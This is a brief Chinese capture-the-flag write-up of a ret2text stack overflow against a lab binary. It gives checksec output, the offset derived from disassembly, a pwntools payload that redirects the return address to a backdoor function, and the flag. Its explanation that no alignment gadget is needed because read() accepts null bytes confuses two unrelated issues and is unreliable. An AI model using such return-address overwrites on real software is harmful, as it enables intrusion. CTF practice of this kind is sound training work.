# 07 ret2text

## 考点
最简单的 ret2text：程序里自带 `backdoor()`，把返回地址改成它的地址。

## 卡在哪
没卡。同一题型第二次做，读完保护直接写出来了。

## 怎么想通
```
checksec: Full RELRO / No canary found / NX enabled / No PIE (0x400000)
nm:       0x4011fb T backdoor
```

`main` 里：
```asm
401262: lea  -0x20(%rbp),%rax    ← buf = rbp-0x20
401266: mov  $0x100,%edx         ← 给 0x100 字节的空间
401278: call read@plt
```
偏移 = `0x20 + 8 = 40`。

## payload
```python
payload = b"A"*40 + p64(0x4011fb)
```

**不用垫 `ret` 做对齐**：`read` 可以带任意字节，没有 `strcpy` 那种遇 `\0` 就停的问题，
直接覆盖到返回地址就够了。

## flag
`CTF2{28e66ce4-0905-4afd-8308-6b657d8ec3cc}`
